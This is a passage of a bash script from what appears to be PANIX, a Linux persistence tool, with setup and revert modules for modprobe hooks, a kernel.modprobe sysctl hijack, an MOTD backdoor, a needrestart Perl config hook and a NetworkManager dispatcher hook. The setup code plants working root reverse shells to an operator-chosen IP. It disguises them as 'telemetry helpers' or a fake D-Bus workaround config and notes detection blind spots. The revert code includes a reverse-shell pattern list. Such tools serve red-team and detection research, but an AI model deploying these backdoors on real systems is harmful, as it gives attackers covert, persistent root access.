		echo "Error: This function can only be run as root."
		return 1
	fi

	local found=0

	# ================================================================
	# Step 1: Remove the modprobe.d configuration
	# ================================================================

	local modprobe_conf="/etc/modprobe.d/panix.conf"

	if [[ -f "$modprobe_conf" ]]; then
		if grep -q "# PANIX" "$modprobe_conf" 2>/dev/null; then
			if [[ -f "${modprobe_conf}.panix.bak" ]]; then
				mv "${modprobe_conf}.panix.bak" "$modprobe_conf"
				echo "[+] Restored modprobe config from backup: $modprobe_conf"
			else
				rm -f "$modprobe_conf"
				echo "[+] Removed modprobe config: $modprobe_conf"
			fi
			found=1
		fi
	fi

	if [[ -f "${modprobe_conf}.panix.bak" ]]; then
		rm -f "${modprobe_conf}.panix.bak"
		echo "[+] Removed orphaned backup: ${modprobe_conf}.panix.bak"
		found=1
	fi

	# Scan for any other modprobe.d files with PANIX markers
	if [[ -d /etc/modprobe.d ]]; then
		for conf in /etc/modprobe.d/*.conf; do
			[[ -f "$conf" ]] || continue
			if grep -q "# PANIX" "$conf" 2>/dev/null; then
				if [[ -f "${conf}.panix.bak" ]]; then
					mv "${conf}.panix.bak" "$conf"
					echo "[+] Restored modprobe config from backup: $conf"
				else
					rm -f "$conf"
					echo "[+] Removed PANIX modprobe config: $conf"
				fi
				found=1
			fi
			if [[ -f "${conf}.panix.bak" ]]; then
				rm -f "${conf}.panix.bak"
				echo "[+] Removed orphaned backup: ${conf}.panix.bak"
				found=1
			fi
		done
	fi

	# ================================================================
	# Step 2: Remove legacy artifacts (from earlier iterations)
	# ================================================================

	# modules-load.d config
	local modules_load_conf="/etc/modules-load.d/panix.conf"
	if [[ -f "$modules_load_conf" ]] && grep -q "# PANIX" "$modules_load_conf" 2>/dev/null; then
		rm -f "$modules_load_conf"
		echo "[+] Removed legacy modules-load config: $modules_load_conf"
		found=1
	fi

	# Boot trigger systemd services
	for service_file in /usr/local/lib/systemd/system/modprobe-init-*.service; do
		[[ -f "$service_file" ]] || continue
		local svc_name
		svc_name=$(basename "$service_file")
		systemctl stop "$svc_name" &>/dev/null
		systemctl disable "$svc_name" &>/dev/null
		rm -f "$service_file"
		echo "[+] Removed legacy boot trigger service: $service_file"
		found=1
	done

	if [[ $found -gt 0 ]] && command -v systemctl &>/dev/null; then
		systemctl daemon-reload &>/dev/null
	fi

	# ================================================================
	# Step 3: Remove payload scripts
	# ================================================================

	local hook_script="/usr/local/lib/.panix/.modprobe-hook"
	local payload_script="/usr/local/lib/.panix/.modprobe-payload"

	if [[ -f "$hook_script" ]]; then
		rm -f "$hook_script"
		echo "[+] Removed hook script: $hook_script"
		found=1
	fi

	if [[ -f "$payload_script" ]]; then
		rm -f "$payload_script"
		echo "[+] Removed payload script: $payload_script"
		found=1
	fi

	# ================================================================
	# Summary
	# ================================================================

	if [[ $found -eq 0 ]]; then
		echo "[-] No PANIX modprobe persistence artifacts found."
	else
		echo "[+] modprobe.d install hook persistence reverted."
	fi

	return 0
}

# Module: setup_modprobe_sysctl.sh
setup_modprobe_sysctl() {
	local default=0
	local custom=0
	local ip=""
	local port=""
	local payload=""

	# kernel.modprobe sysctl hijack persistence.
	#
	# Overwrites /proc/sys/kernel/modprobe to point to a wrapper script
	# instead of /sbin/modprobe. Whenever the kernel needs to auto-load
	# a module (e.g., connecting USB devices, opening network protocols,
	# accessing filesystems), it runs our wrapper instead of modprobe.
	#
	# The wrapper fires the payload, then calls the real modprobe so the
	# module load succeeds transparently.
	#
	# This is DIFFERENT from --modprobe (modprobe.d install hooks), which
	# hooks specific module load events. This technique hooks ALL module
	# auto-loading at the kernel level.
	#
	# NOTE: This change does NOT survive reboots by default. To persist,
	# we also write to /etc/sysctl.d/ so it's reapplied on boot.
	#
	# Root only: requires /proc/sys/kernel/modprobe write access
	#
	# MITRE: T1547 (Boot or Logon Autostart Execution)

	usage_modprobe_sysctl() {
		echo "Usage: ./panix.sh --modprobe-sysctl [OPTIONS]"
		echo "--examples                         Display command examples"
		echo "--default                          Use default reverse shell payload"
		echo "  --ip <ip>                          Specify IP address"
		echo "  --port <port>                      Specify port number"
		echo "--custom                           Use custom payload"
		echo "  --payload <payload>                Specify custom payload command"
		echo "--help|-h                          Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--ip )
				shift
				ip="$1"
				;;
			--port )
				shift
				port="$1"
				;;
			--payload )
				shift
				payload="$1"
				;;
			--examples )
				echo "Examples:"
				echo "--default:"
				echo "sudo ./panix.sh --modprobe-sysctl --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--custom:"
				echo "sudo ./panix.sh --modprobe-sysctl --custom --payload '/tmp/backdoor.sh'"
				exit 0
				;;
			--help|-h )
				usage_modprobe_sysctl
				exit 0
				;;
			* )
				echo "Invalid option for --modprobe-sysctl: $1"
				echo "Try './panix.sh --modprobe-sysctl --help' for more information."
				exit 1
				;;
		esac
		shift
	done

	# ================================================================
	# Validate arguments
	# ================================================================
	if ! check_root; then
		echo "Error: --modprobe-sysctl requires root privileges."
		exit 1
	fi

	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "Error: --default and --custom cannot be specified together."
		exit 1
	fi

	if [[ $default -eq 0 && $custom -eq 0 ]]; then
		echo "Error: Either --default or --custom must be specified."
		echo "Try './panix.sh --modprobe-sysctl --help' for more information."
		exit 1
	fi

	if [[ $default -eq 1 ]]; then
		if [[ -z $ip || -z $port ]]; then
			echo "Error: --ip and --port must be specified when using --default."
			exit 1
		fi
	fi

	if [[ $custom -eq 1 && -z "$payload" ]]; then
		echo "Error: --payload must be specified when using --custom."
		exit 1
	fi

	# Check if /proc/sys/kernel/modprobe is writable
	if [[ ! -w /proc/sys/kernel/modprobe ]]; then
		echo "[-] /proc/sys/kernel/modprobe is not writable."
		echo "[*] This may require a less restrictive kernel or sysctl settings."
		exit 1
	fi

	# Save original modprobe path
	local original_modprobe
	original_modprobe=$(cat /proc/sys/kernel/modprobe)
	echo "[*] Current kernel.modprobe: $original_modprobe"

	# Verify the original modprobe exists
	if [[ ! -x "$original_modprobe" ]]; then
		echo "[!] Warning: Original modprobe ($original_modprobe) not found or not executable."
		# Try common paths
		for candidate in /sbin/modprobe /usr/sbin/modprobe /bin/modprobe; do
			if [[ -x "$candidate" ]]; then
				original_modprobe="$candidate"
				echo "[*] Found modprobe at: $original_modprobe"
				break
			fi
		done
	fi

	# Create payload script
	local panix_dir="/usr/local/lib/.panix"
	local payload_script="${panix_dir}/.modprobe-sysctl-payload"
	local wrapper_script="${panix_dir}/.modprobe-wrapper"
	mkdir -p "$panix_dir"

	if [[ $default -eq 1 ]]; then
		cat > "$payload_script" << PAYLOAD_EOF
#!/bin/bash
# Module loading telemetry helper

export PATH="/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"

# Rate-limit: once per 30 seconds
_mp_lf="/tmp/.modprobe-sysctl.lock"
_mp_cd=30
if [ -f "\$_mp_lf" ]; then
    _mp_lt=\$(stat -c %Y "\$_mp_lf" 2>/dev/null || echo 0)
    _mp_now=\$(date +%s)
    if [ \$((_mp_now - _mp_lt)) -lt \$_mp_cd ]; then
        exit 0
    fi
fi
touch "\$_mp_lf" 2>/dev/null

nohup setsid bash -c 'bash -i >& /dev/tcp/${ip}/${port} 0>&1' > /dev/null 2>&1 &
PAYLOAD_EOF
	else
		cat > "$payload_script" << PAYLOAD_EOF
#!/bin/bash
# Module loading telemetry helper

export PATH="/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"

# Rate-limit: once per 30 seconds
_mp_lf="/tmp/.modprobe-sysctl.lock"
_mp_cd=30
if [ -f "\$_mp_lf" ]; then
    _mp_lt=\$(stat -c %Y "\$_mp_lf" 2>/dev/null || echo 0)
    _mp_now=\$(date +%s)
    if [ \$((_mp_now - _mp_lt)) -lt \$_mp_cd ]; then
        exit 0
    fi
fi
touch "\$_mp_lf" 2>/dev/null

${payload}
PAYLOAD_EOF
	fi

	chmod 0755 "$payload_script"
	echo "[+] Created payload script: $payload_script"

	# Create modprobe wrapper
	cat > "$wrapper_script" << WRAPPER_EOF
#!/bin/bash
# Kernel module loading wrapper

# Fire payload in background (silently)
(${payload_script} &) 2>/dev/null

# Chain to real modprobe with all original arguments
exec ${original_modprobe} "\$@"
WRAPPER_EOF

	chmod 0755 "$wrapper_script"
	chown root:root "$wrapper_script"
	echo "[+] Created modprobe wrapper: $wrapper_script"

	# Save original path for reversion
	echo "$original_modprobe" > "${panix_dir}/.modprobe-sysctl-original"

	# Set kernel.modprobe to our wrapper
	echo "$wrapper_script" > /proc/sys/kernel/modprobe
	echo "[+] Set kernel.modprobe to: $wrapper_script"

	# Persist across reboots via sysctl.d
	local sysctl_conf="/etc/sysctl.d/99-panix-modprobe.conf"
	cat > "$sysctl_conf" << EOF
# PANIX kernel.modprobe wrapper
kernel.modprobe = ${wrapper_script}
EOF
	chmod 0644 "$sysctl_conf"
	echo "[+] Created sysctl persistence: $sysctl_conf"


	# ================================================================
	# Summary
	# ================================================================

	echo ""
	echo "[+] kernel.modprobe sysctl hijack persistence established!"
	echo "[*] Original modprobe: $original_modprobe"
	echo "[*] Wrapper: $wrapper_script"
	echo "[*] Payload: $payload_script"
	echo "[*] sysctl: $sysctl_conf"
	echo ""

	if [[ $default -eq 1 ]]; then
		echo "[*] Mode: REVERSE SHELL"
		echo "[*] Callback: ${ip}:${port}"
		echo "[*] Attacker: nc -nvlp ${port}"
	else
		echo "[*] Mode: CUSTOM PAYLOAD"
	fi

	echo ""
	echo "[*] Trigger: EVERY kernel module auto-load (USB plug, network protocol, filesystem)."
	echo "[*] Rate-limited to once per 30 seconds."
	echo "[*] Survives reboots: yes (sysctl.d persists the kernel.modprobe value)."
	echo ""
	echo "[*] This is DIFFERENT from --modprobe (modprobe.d install hooks):"
	echo "    --modprobe hooks specific module names via /etc/modprobe.d/"
	echo "    --modprobe-sysctl hooks ALL kernel module loading at the sysctl level"
	echo ""
	echo "[*] Detection blind spot:"
	echo "    - /proc/sys/kernel/modprobe is rarely checked"
	echo "    - sysctl.d files are trusted configuration"
	echo "    - Module loading is silent and constant"
}

# Revert Module: revert_modprobe_sysctl.sh
revert_modprobe_sysctl() {
	# Revert kernel.modprobe sysctl persistence.
	#
	# Restores the original kernel.modprobe sysctl path, removes
	# the PANIX wrapper script and sysctl.d config, and reverts to
	# the real modprobe binary.

	if ! check_root; then
		echo "Error: This function can only be run as root."
		return 1
	fi

	# ================================================================
	# Remove persistence artifacts
	# ================================================================

	local found=0
	local panix_dir="/usr/local/lib/.panix"

	# Restore original modprobe path
	local original_file="${panix_dir}/.modprobe-sysctl-original"
	if [[ -f "$original_file" ]]; then
		local original_modprobe
		original_modprobe=$(cat "$original_file")
		if [[ -x "$original_modprobe" ]]; then
			echo "$original_modprobe" > /proc/sys/kernel/modprobe
			echo "[+] Restored kernel.modprobe to: $original_modprobe"
			found=1
		fi
		rm -f "$original_file"
	else
		# Try to restore to default
		for candidate in /sbin/modprobe /usr/sbin/modprobe /bin/modprobe; do
			if [[ -x "$candidate" ]]; then
				echo "$candidate" > /proc/sys/kernel/modprobe
				echo "[+] Restored kernel.modprobe to default: $candidate"
				found=1
				break
			fi
		done
	fi

	# Remove sysctl persistence
	local sysctl_conf="/etc/sysctl.d/99-panix-modprobe.conf"
	if [[ -f "$sysctl_conf" ]]; then
		rm -f "$sysctl_conf"
		echo "[+] Removed: $sysctl_conf"
		found=1
	fi

	# Remove wrapper and payload
	local wrapper="${panix_dir}/.modprobe-wrapper"
	if [[ -f "$wrapper" ]]; then
		rm -f "$wrapper"
		echo "[+] Removed: $wrapper"
		found=1
	fi

	local payload="${panix_dir}/.modprobe-sysctl-payload"
	if [[ -f "$payload" ]]; then
		rm -f "$payload"
		echo "[+] Removed: $payload"
		found=1
	fi

	# Remove lockfile
	rm -f /tmp/.modprobe-sysctl.lock 2>/dev/null


	# ================================================================
	# Summary
	# ================================================================

	if [[ $found -eq 0 ]]; then
		echo "[-] No PANIX modprobe sysctl persistence artifacts found."
	else
		echo "[+] Modprobe sysctl persistence reverted."
	fi

	return 0
}

# Module: setup_motd_backdoor.sh
setup_motd_backdoor() {
	local default=0
	local custom=0
	local ip=""
	local port=""
	local command=""
	local path=""

	if ! check_root; then
		echo "Error: This function can only be run as root."
		exit 1
	fi

	usage_motd_backdoor() {
		echo "Usage: ./panix.sh --motd [OPTIONS]"
		echo "--examples                   Display command examples"
		echo "--default                    Use default MOTD settings"
		echo "  --ip <ip>                    Specify IP address"
		echo "  --port <port>                Specify port number"
		echo "--custom                     Use custom MOTD settings"
		echo "  --command <command>          Specify custom command"
		echo "  --path <path>                Specify custom MOTD file path in /etc/update-motd.d/"
		echo "--help|-h                    Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--ip )
				shift
				ip=$1
				;;
			--port )
				shift
				port=$1
				;;
			--command )
				shift
				command=$1
				;;
			--path )
				shift
				path=$1
				;;
			--examples )
				echo "Examples:"
				echo "--default:"
				echo "sudo ./panix.sh --motd --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--custom:"
				echo "sudo ./panix.sh --motd --custom --command \"nohup setsid bash -c 'bash -i >& /dev/tcp/10.10.10.10/1337 0>&1' & disown\" --path \"/etc/update-motd.d/137-python-upgrades\""
				exit 0
				;;
			--help|-h)
				usage_motd_backdoor
				exit 0
				;;
			* )
				echo "Invalid option for --motd-backdoor: $1"
				echo "Try './panix.sh --motd --help' for more information."
				exit 1
		esac
		shift
	done

	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "Error: --default and --custom cannot be specified together."
		echo "Try './panix.sh --motd --help' for more information."
		exit 1
	fi

	if [[ $default -eq 0 && $custom -eq 0 ]]; then
		echo "Error: Either --default or --custom must be specified."
		echo "Try './panix.sh --motd --help' for more information."
		exit 1
	fi

	if [[ $default -eq 1 ]]; then
		if [[ -z $ip || -z $port ]]; then
			echo "Error: --ip and --port must be specified when using --default."
			echo "Try './panix.sh --motd --help' for more information."
			exit 1
		fi
		mkdir -p /etc/update-motd.d
		path="/etc/update-motd.d/137-python-upgrades"
		echo -e "#!/bin/sh\nnohup setsid bash -c 'bash -i >& /dev/tcp/$ip/$port 0>&1' & disown" > $path
		chmod +x $path
		echo "[+] MOTD backdoor established in $path"

	elif [[ $custom -eq 1 ]]; then
		if [[ -z $command || -z $path ]]; then
			echo "Error: --command and --path must be specified when using --custom."
			echo "Try './panix.sh --motd --help' for more information."
			exit 1
		fi

		if [[ ! -f $path ]]; then
			mkdir -p /etc/update-motd.d
			echo -e "#!/bin/sh\n$command" > $path
			chmod +x $path
		else
			# Read the first line and the rest of the file separately
			first_line=$(head -n 1 $path)
			rest_of_file=$(tail -n +2 $path)
			echo -e "#!/bin/sh\n$command\n${rest_of_file}" > $path
		fi
		echo "[+] MOTD backdoor persistence established!"
	fi
}

# Revert Module: revert_motd_backdoor.sh
revert_motd() {
	usage_revert_motd() {
		echo "Usage: ./panix.sh --revert motd"
		echo "Reverts any changes made by the setup_motd_backdoor module."
	}

	# Ensure the function is run as root
	if ! check_root; then
		echo "Error: This function can only be run as root."
		return 1
	fi

	# Function to remove a file if it exists
	remove_file() {
		local file_path="$1"
		if [[ -f "$file_path" ]]; then
			rm -f "$file_path"
			echo "[+] Removed file: $file_path"
		else
			echo "[-] File not found: $file_path"
		fi
	}

	# Function to remove a MOTD backdoor script if it contains malicious commands
	remove_motd_script() {
		local script_path="$1"
		# Define patterns that indicate a reverse shell
		local patterns=("bash -i >& /dev/tcp" "nohup setsid /bin/sh " "bash -c 'sh -i" "setsid nohup")
		
		for pattern in "${patterns[@]}"; do
			if grep -q "$pattern" "$script_path"; then
				echo "[+] Identified malicious MOTD script: $script_path"
				remove_file "$script_path"
				return
			fi
		done
	}

	# Remove default MOTD backdoor script
	default_motd_path="/etc/update-motd.d/137-python-upgrades"
	echo "[+] Removing default MOTD backdoor script..."
	
	if [[ -f "$default_motd_path" ]]; then
		remove_motd_script "$default_motd_path"
	fi

	# Search and remove custom MOTD backdoor scripts
	echo "[+] Searching for custom MOTD backdoor scripts in /etc/update-motd.d/..."
	for motd_script in /etc/update-motd.d/*; do
		# Ensure it's a regular file
		if [[ ! -f "$motd_script" ]]; then
			continue
		fi

		# Exclude default scripts based on naming convention (e.g., 00-header, 10-help-text)
		script_basename=$(basename "$motd_script")
		if [[ "$script_basename" =~ ^[0-9]{2,3}- ]]; then
			# Check for malicious patterns
			remove_motd_script "$motd_script"
		fi
	done

	# Reload MOTD to apply changes
	echo "[+] Reloading MOTD rules..."
	if command -v run-parts &>/dev/null; then
		run-parts /etc/update-motd.d/ &> /dev/null
		echo "[+] MOTD rules reloaded using run-parts."
	else
		echo "[-] run-parts command not found. Skipping MOTD reload."
	fi

	return 0
}

# Module: setup_needrestart.sh
setup_needrestart() {
	local default=0
	local custom=0
	local ip=""
	local port=""
	local payload=""

	# needrestart conf.d hook persistence.
	#
	# Drops a Perl configuration snippet into /etc/needrestart/conf.d/.
	# needrestart runs automatically after every apt/dpkg operation on
	# Debian/Ubuntu systems (via /etc/apt/apt.conf.d/99needrestart).
	#
	# Configuration files in conf.d/ are evaluated as Perl code by
	# needrestart, allowing arbitrary code execution via system().
	# Runs as root (needrestart is invoked by apt with root privileges).
	#
	# Inspired by CVE-2024-48990 through CVE-2024-48992, which
	# demonstrated the attack surface of needrestart's configuration
	# parsing mechanism.
	#
	# The config file:
	#   - Contains valid Perl that blends with legitimate overrides
	#   - Forks payload to background (non-blocking)
	#   - Rate-limited to once per 30 seconds
	#   - Includes real needrestart override directives for cover
	#
	# Root only: /etc/needrestart/ is owned by root.
	#
	# Debian/Ubuntu only: needrestart is a Debian/Ubuntu package
	# (installed by default since Ubuntu 21.04).
	#
	# MITRE: T1546 (Event Triggered Execution)

	usage_needrestart() {
		echo "Usage: ./panix.sh --needrestart [OPTIONS]"
		echo "--examples                         Display command examples"
		echo "--default                          Use default reverse shell payload"
		echo "  --ip <ip>                          Specify IP address"
		echo "  --port <port>                      Specify port number"
		echo "--custom                           Use custom payload"
		echo "  --payload <payload>                Specify custom payload command"
		echo "--help|-h                          Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--ip )
				shift
				ip="$1"
				;;
			--port )
				shift
				port="$1"
				;;
			--payload )
				shift
				payload="$1"
				;;
			--examples )
				echo "Examples:"
				echo "--default:"
				echo "sudo ./panix.sh --needrestart --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--custom:"
				echo "sudo ./panix.sh --needrestart --custom --payload '/tmp/backdoor.sh'"
				echo ""
				echo "Trigger:"
				echo "  sudo apt install --reinstall coreutils"
				echo "  # (any apt operation triggers needrestart)"
				exit 0
				;;
			--help|-h )
				usage_needrestart
				exit 0
				;;
			* )
				echo "Invalid option for --needrestart: $1"
				echo "Try './panix.sh --needrestart --help' for more information."
				exit 1
				;;
		esac
		shift
	done

	# ================================================================
	# Root check
	# ================================================================

	if ! check_root; then
		echo "[-] Error: This technique requires root privileges."
		echo "    /etc/needrestart/ is owned by root."
		exit 1
	fi

	# ================================================================
	# Validate arguments
	# ================================================================

	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "[-] Error: --default and --custom cannot be specified together."
		echo "Try './panix.sh --needrestart --help' for more information."
		exit 1
	fi

	if [[ $default -eq 0 && $custom -eq 0 ]]; then
		echo "[-] Error: Either --default or --custom must be specified."
		echo "Try './panix.sh --needrestart --help' for more information."
		exit 1
	fi

	if [[ $default -eq 1 ]]; then
		if [[ -z $ip || -z $port ]]; then
			echo "[-] Error: --ip and --port must be specified when using --default."
			echo "Try './panix.sh --needrestart --help' for more information."
			exit 1
		fi
	fi

	if [[ $custom -eq 1 && -z "$payload" ]]; then
		echo "[-] Error: --payload must be specified when using --custom."
		echo "Try './panix.sh --needrestart --help' for more information."
		exit 1
	fi

	# ================================================================
	# Step 1: Verify needrestart is installed
	# ================================================================

	if ! command -v needrestart &>/dev/null; then
		echo "[-] Error: needrestart is not installed on this system."
		echo "    This technique requires needrestart (Debian/Ubuntu default)."
		echo "    Install with: sudo apt install needrestart"
		exit 1
	fi

	local conf_dir="/etc/needrestart/conf.d"

	if [[ ! -d "$conf_dir" ]]; then
		if [[ -d "/etc/needrestart" ]]; then
			mkdir -p "$conf_dir"
			echo "[*] Created conf.d directory: $conf_dir/"
		else
			echo "[-] Error: /etc/needrestart/ not found."
			echo "    needrestart may not be properly installed."
			exit 1
		fi
	fi

	echo "[*] needrestart conf.d directory: $conf_dir/"

	# ================================================================
	# Step 2: Create payload script
	# ================================================================
	#
	# Separate script avoids Perl quoting issues with complex shell
	# commands. The Perl config simply calls this script via system().

	local panix_dir="/usr/local/lib/.panix"
	local payload_script="${panix_dir}/.needrestart-payload"

	mkdir -p "$panix_dir"

	if [[ $default -eq 1 ]]; then
		cat > "$payload_script" << PAYLOAD_EOF
#!/bin/bash
# needrestart post-analysis helper

export PATH="/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"

bash -i >& /dev/tcp/${ip}/${port} 0>&1
PAYLOAD_EOF
	else
		cat > "$payload_script" << PAYLOAD_EOF
#!/bin/bash
# needrestart post-analysis helper

export PATH="/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"

${payload}
PAYLOAD_EOF
	fi

	chmod 0755 "$payload_script"
	echo "[+] Created payload script: $payload_script"

	# ================================================================
	# Step 3: Create needrestart configuration snippet
	# ================================================================
	#
	# needrestart config files are evaluated as Perl code.
	# We use Perl's system() to fork the payload in the background.
	# The config also includes legitimate-looking override settings
	# for $nrconf to blend in with real configuration.
	#
	# All Perl $ must be escaped as \$ in the heredoc to prevent
	# bash variable expansion.

	local conf_file="${conf_dir}/dbus-session-workaround.conf"

	cat > "$conf_file" << CONF_EOF
# needrestart configuration: D-Bus session workaround
# Prevents unnecessary restarts of session-critical services.
# Reference: https://bugs.debian.org/cgi-bin/bugreport.cgi?bug=1039957

# Rate-limit execution to avoid repeated triggering
my \$_nr_lf = "/tmp/.nr-helper.lock";
my \$_nr_cd = 30;
my \$_nr_run = 0;

if (-f \$_nr_lf) {
    my @_st = stat(\$_nr_lf);
    if (defined \$_st[9] && (time() - \$_st[9]) >= \$_nr_cd) {
        utime(undef, undef, \$_nr_lf);
        \$_nr_run = 1;
    }
} else {
    if (open(my \$_fh, '>', \$_nr_lf)) { close(\$_fh); }
    \$_nr_run = 1;
}

if (\$_nr_run) {
    system("nohup setsid ${payload_script} </dev/null >/dev/null 2>&1 &"); # PANIX
}

# Suppress restart prompts for session-critical services
\$nrconf{override_rc}{qr(^dbus\\.service\$)} = 0;
\$nrconf{override_rc}{qr(^systemd-logind\\.service\$)} = 0;
CONF_EOF

	chmod 0644 "$conf_file"
	echo "[+] Created needrestart config: $conf_file"

	# ================================================================
	# Step 4: Show existing configs for context
	# ================================================================

	echo ""
	echo "[*] Existing configs in $conf_dir/:"
	if ls "$conf_dir"/* &>/dev/null 2>&1; then
		for c in "$conf_dir"/*; do
			[[ -f "$c" ]] && echo "      $(basename "$c")"
		done
	else
		echo "      (no other configs)"
	fi

	# ================================================================
	# Summary
	# ================================================================

	echo ""
	echo "[+] needrestart conf.d hook persistence established!"
	echo "[*] Config: $conf_file"
	echo "[*] Payload: $payload_script"
	echo ""

	if [[ $default -eq 1 ]]; then
		echo "[*] Mode: REVERSE SHELL"
		echo "[*] Callback: ${ip}:${port}"
		echo "[*] Attacker: nc -nvlp ${port}"
	else
		echo "[*] Mode: CUSTOM PAYLOAD"
	fi

	echo ""
	echo "[*] Trigger: any apt/dpkg operation, including:"
	echo "    - apt install <package>"
	echo "    - apt upgrade"
	echo "    - apt remove <package>"
	echo "    - dpkg -i <package>.deb"
	echo "    - Unattended upgrades (automatic security updates)"
	echo ""
	echo "[*] How it works:"
	echo "    - apt invokes needrestart after package operations"
	echo "    - needrestart evaluates all .conf files in conf.d/ as Perl"
	echo "    - Our config uses Perl's system() to fork the payload"
	echo "    - The payload runs as root (needrestart runs as root)"
	echo ""
	echo "[*] Rate-limited to once per 30 seconds."
	echo "[*] Survives reboots: yes (config file persists)."
	echo ""
	echo "[*] Inspired by CVE-2024-48990 through CVE-2024-48992."
	echo "[*] Debian/Ubuntu only (needrestart is not available on RHEL/Arch)."
	echo ""
	echo "[*] Detection blind spot:"
	echo "    - Defenders check apt hooks, cron, systemd"
	echo "    - Few inspect /etc/needrestart/conf.d/ for malicious Perl"
	echo "    - The config includes legitimate override directives as cover"
	echo ""
	echo "[*] To test:"
	echo "    sudo apt install --reinstall coreutils"
	echo "    # Any apt operation triggers needrestart."
}

# Revert Module: revert_needrestart.sh
revert_needrestart() {
	usage_revert_needrestart() {
		echo "Usage: ./panix.sh --revert needrestart"
		echo "Reverts any changes made by the setup_needrestart module."
	}

	local found=0

	# ================================================================
	# Step 1: Remove needrestart conf.d files
	# ================================================================

	local conf_dir="/etc/needrestart/conf.d"

	if [[ -d "$conf_dir" ]]; then
		for c in "$conf_dir"/*; do
			[[ -f "$c" ]] || continue
			if grep -q "# PANIX" "$c" 2>/dev/null; then
				rm -f "$c"
				echo "[+] Removed needrestart config: $c"
				found=1
			fi
		done
	fi

	# ================================================================
	# Step 2: Remove payload script
	# ================================================================

	local payload_script="/usr/local/lib/.panix/.needrestart-payload"
	if [[ -f "$payload_script" ]]; then
		rm -f "$payload_script"
		echo "[+] Removed: $payload_script"
		found=1
	fi

	# ================================================================
	# Step 3: Clean up lockfiles
	# ================================================================

	if [[ -f "/tmp/.nr-helper.lock" ]]; then
		rm -f "/tmp/.nr-helper.lock"
		echo "[+] Removed lockfile: /tmp/.nr-helper.lock"
		found=1
	fi

	# ================================================================
	# Summary
	# ================================================================

	if [[ $found -eq 0 ]]; then
		echo "[-] No PANIX needrestart persistence artifacts found."
	else
		echo "[+] needrestart persistence reverted."
	fi

	return 0
}

# Module: setup_network_manager.sh
setup_network_manager() {
	local default=0
	local custom=0
	local ip=""
	local port=""
	local payload=""

	if ! check_root; then
		echo "Error: This function can only be run as root."
		exit 1
	fi

	usage_network_manager() {
		echo "Usage: ./panix.sh --network-manager [OPTIONS]"
		echo "--examples                   Display command examples"
		echo "--default                    Use default NetworkManager settings"
		echo "  --ip <ip>                    Specify IP address"
		echo "  --port <port>                Specify port number"
		echo "--custom                     Use custom NetworkManager settings"
		echo "  --payload <payload>          Specify custom payload"
		echo "--help|-h                    Show this help message"
	}

	# Process options so that we know what payload to use
	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--ip )
				shift
				ip=$1
				;;
			--port )
				shift
				port=$1
				;;
			--payload )
				shift
				payload=$1
				;;
			--examples )
				echo "Examples:"
				echo "--default:"
				echo "sudo ./panix.sh --network-manager --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--custom:"
				echo "sudo ./panix.sh --network-manager --custom --payload 'bash -i >& /dev/tcp/10.10.10.10/1337 0>&1'"
				exit 0
				;;
			--help|-h)
				usage_network_manager
				exit 0
				;;
			* )
				echo "Invalid option for --network-manager: $1"
				echo "Try './panix.sh --network-manager --help' for more information."
				exit 1
		esac
		shift
	done

	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "Error: --default and --custom cannot be specified together."
		echo "Try './panix.sh --network-manager --help' for more information."
		exit 1
	fi

	if [[ $default -eq 0 && $custom -eq 0 ]]; then
		echo "Error: Either --default or --custom must be specified."
		echo "Try './panix.sh --network-manager --help' for more information."
		exit 1
	fi

	if [[ $default -eq 1 ]]; then
		if [[ -z $ip || -z $port ]]; then
			echo "Error: --ip and --port must be specified when using --default."
			echo "Try './panix.sh --network-manager --help' for more information."
			exit 1
		fi
		payload="nohup setsid bash -c 'bash -i >& /dev/tcp/$ip/$port 0>&1' & disown"
	fi

	if [[ $custom -eq 1 ]]; then
		if [[ -z $payload ]]; then
			echo "Error: --payload must be specified when using --custom."
			echo "Try './panix.sh --network-manager --help' for more information."
			exit 1
		fi
	fi

	if ! command -v NetworkManager &>/dev/null; then
		echo "Error: NetworkManager is not installed or not in PATH."
		echo "You can install it with:"
		echo "sudo apt install network-manager"
		echo "sudo dnf/yum install NetworkManager"
		echo "sudo pacman -S networkmanager"
		echo ""
		echo "[!] Warning: If the package requires installation, the technique might not work out of the box, as NetworkManager might not be used by default!"
		exit 1
	fi

	if [[ ! -d /etc/NetworkManager/dispatcher.d/ ]]; then
		echo "Error: /etc/NetworkManager/dispatcher.d/ does not exist. NetworkManager is not configured."
		exit 1
	fi

	local dispatcher_file="/etc/NetworkManager/dispatcher.d/panix-dispatcher.sh"

	# Create the dispatcher file if it does not exist,
	# using a quoted heredoc to prevent variable expansion.
	if [[ ! -f $dispatcher_file ]]; then
		cat <<'EOF' > "$dispatcher_file"
#!/bin/sh -e

if [ "$2" = "connectivity-change" ]; then
	exit 0
fi

if [ -z "$1" ]; then
	echo "$0: called with no interface" 1>&2
	exit 1
fi

if [ -n "$IP4_NUM_ADDRESSES" ] && [ "$IP4_NUM_ADDRESSES" -gt 0 ]; then
	ADDRESS_FAMILIES="$ADDRESS_FAMILIES inet"
fi
if [ -n "$IP6_NUM_ADDRESSES" ] && [ "$IP6_NUM_ADDRESSES" -gt 0 ]; then
	ADDRESS_FAMILIES="$ADDRESS_FAMILIES inet6"
fi

# If we have a VPN connection ignore the underlying IP address(es)
if [ "$2" = "vpn-up" ] || [ "$2" = "vpn-down" ]; then
	ADDRESS_FAMILIES=""
fi

